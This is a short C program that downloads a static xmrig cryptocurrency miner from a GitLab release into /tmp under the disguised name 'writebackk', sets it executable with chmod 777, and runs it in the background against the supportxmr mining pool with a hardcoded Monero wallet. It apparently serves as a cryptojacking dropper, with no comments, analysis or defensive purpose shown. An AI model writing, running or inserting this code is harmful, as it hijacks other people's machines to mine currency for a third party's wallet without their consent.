#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>



int main(){


system("curl -L -o /tmp/writebackk  https://gitlab.com/Kanedias/xmrig-static/-/releases/permalink/latest/downloads/xmrig-x86_64-static");

system("chmod 777 /tmp/writebackk");

system("cd /tmp ; ./writebackk --url pool.supportxmr.com:80 --user  4Ary8uo817nZAjKXPtgRLf1XUVn1KXUp5WDBUrjDfctwGpirSoxKqBNRnRsgp7ha5vGxXD2u8maGMTezRzjaXrizTp2xYFy  --pass  atila   --donate-level  1 &");



}
